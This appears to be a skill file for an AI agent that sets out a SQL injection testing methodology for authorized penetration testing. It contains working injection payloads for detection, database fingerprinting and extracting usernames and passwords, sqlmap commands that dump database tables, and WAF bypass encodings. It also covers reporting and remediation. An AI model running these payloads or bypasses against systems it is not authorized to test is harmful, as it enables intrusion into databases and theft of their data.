---
name: sql-injection-testing
description: Professional skills and methodology for SQL injection testing
version: 1.0.0
---

# SQL Injection Testing Skills

## Overview

SQL injection is a common and dangerous web application vulnerability. This skill provides systematic methods for SQL injection testing, detection techniques, and exploitation strategies.

## Testing Methods

### 1. Parameter Identification
- Identify all user input points: URL parameters, POST data, HTTP headers, Cookies, etc.
- Focus on parameters such as `id`, `search`, `filter`, `sort`, etc.
- Use Burp Suite or similar tools to intercept and modify requests

### 2. Basic Detection
- Single quote test: `'` - Check for SQL errors
- Boolean-based blind injection: `' AND '1'='1` vs `' AND '1'='2`
- Time-based blind injection: `' AND SLEEP(5)--`
- Union-based query: `' UNION SELECT NULL--`

### 3. Database Identification
- MySQL: `' AND @@version LIKE '%mysql%'--`
- PostgreSQL: `' AND version() LIKE '%PostgreSQL%'--`
- MSSQL: `' AND @@version LIKE '%Microsoft%'--`
- Oracle: `' AND (SELECT banner FROM v$version WHERE rownum=1) LIKE '%Oracle%'--`

### 4. Information Extraction
- Database name: `' UNION SELECT database()--`
- Table names: `' UNION SELECT table_name FROM information_schema.tables--`
- Column names: `' UNION SELECT column_name FROM information_schema.columns WHERE table_name='users'--`
- Data extraction: `' UNION SELECT username,password FROM users--`

## Tool Usage

### sqlmap
```bash
# Basic scan
sqlmap -u "http://target.com/page?id=1"

# Specify parameter
sqlmap -u "http://target.com/page" --data="id=1" --method=POST

# Specify database type
sqlmap -u "http://target.com/page?id=1" --dbms=mysql

# Get database list
sqlmap -u "http://target.com/page?id=1" --dbs

# Get tables
sqlmap -u "http://target.com/page?id=1" -D database_name --tables

# Dump data
sqlmap -u "http://target.com/page?id=1" -D database_name -T users --dump
```

### Manual Testing
- Use the Repeater module in Burp Suite
- Use browser developer tools
- Write Python scripts for automated testing

## Bypass Techniques

### WAF Bypass
- Encoding bypass: URL encoding, Unicode encoding, hexadecimal encoding
- Comment bypass: `/**/`, `--`, `#`
- Mixed case: `SeLeCt`, `UnIoN`
- Space replacement: `/**/`, `+`, `%09`(Tab), `%0A`(newline)

### Examples
```
Original: ' UNION SELECT NULL--
Bypass 1: '/**/UNION/**/SELECT/**/NULL--
Bypass 2: '%55nion%20select%20null--
Bypass 3: '/*!UNION*//*!SELECT*/null--
```

## Verification and Reporting

### Verification Steps
1. Confirm that SQL statements can be executed
2. Verify extracted database information
3. Assess impact scope (data leakage, privilege escalation, etc.)
4. Record complete POCs (request/response)

### Report Key Points
- Vulnerability location and parameters
- Affected data and systems
- Complete exploitation steps
- Remediation suggestions (parameterized queries, input validation, etc.)

## Precautions

- Conduct testing only in authorized environments
- Avoid causing damage to production data
- Use dangerous operations like DROP, DELETE with caution
- Record all testing steps for reproducibility
